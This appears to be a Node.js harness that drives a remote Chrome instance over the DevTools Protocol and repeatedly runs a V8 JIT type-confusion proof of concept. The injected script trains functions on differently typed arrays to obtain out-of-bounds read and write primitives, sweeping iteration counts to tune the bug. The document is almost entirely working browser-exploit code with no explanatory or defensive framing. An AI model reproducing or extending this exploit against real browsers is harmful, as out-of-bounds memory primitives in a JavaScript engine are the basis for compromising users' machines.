const host='192.168.9.96', port='9222';
const ver=await (await fetch(`http://${host}:${port}/json/version`)).json();
const ws=new WebSocket(ver.webSocketDebuggerUrl); let id=0; const pending=new Map();
function send(m,p={},sessionId){return new Promise((res,rej)=>{const mid=++id;pending.set(mid,{res,rej});const msg={id:mid,method:m,params:p};if(sessionId)msg.sessionId=sessionId;ws.send(JSON.stringify(msg));setTimeout(()=>{if(pending.has(mid)){pending.delete(mid);rej(new Error('timeout'));}},20000);});}
ws.addEventListener('message',ev=>{const m=JSON.parse(typeof ev.data==='string'?ev.data:ev.data.toString());if(m.id&&pending.has(m.id)){const p=pending.get(m.id);pending.delete(m.id);m.error?p.rej(new Error(JSON.stringify(m.error))):p.res(m.result);}});
await new Promise((res,rej)=>{ws.addEventListener('open',res);ws.addEventListener('error',rej);setTimeout(()=>rej(new Error('open timeout')),8000);});
function mk(N){
return `
function foo(y) { x = y; }
function oobRead() { return [x[20],x[24]]; }
function oobWrite(addr) { x[24] = addr; }
var arr0 = new Array(10); arr0.fill(1);arr0.a = 1;
var arr1 = new Array(10); arr1.fill(2);arr1.a = 1;
var arr2 = new Array(10); arr2.fill(3); arr2.a = 1;
var x = arr0;
var arr = new Array(30); arr.fill(4); arr.a = 1;
var b = new Array(1); b.fill(1);
var writeArr = [1.1];
for (let i = 0; i < ${N}; i++) {
  if (i == ${N-2}) arr2[0] = 1.1;
  foo(arr1);
}
x[0] = 1.1;
for (let i = 0; i < 20000; i++) { oobRead(); }
for (let i = 0; i < 20000; i++) oobWrite(1.1);
foo(arr);
var r = oobRead();
JSON.stringify({r0:String(r[0]), r1:String(r[1]), x0:String(x[0]), xlen:x.length, isArr:x===arr});
`;}
const Ns=process.argv.slice(2).map(Number);
for(const N of Ns){
  try{
    const t=await send('Target.createTarget',{url:'about:blank'});
    const a=await send('Target.attachToTarget',{targetId:t.targetId,flatten:true});
    const r=await send('Runtime.evaluate',{expression:mk(N),returnByValue:true},a.sessionId);
    console.log(N, r.result&&r.result.value);
    await send('Target.closeTarget',{targetId:t.targetId});
  }catch(e){console.log(N,'ERR',e.message);}
}
ws.close();process.exit(0);
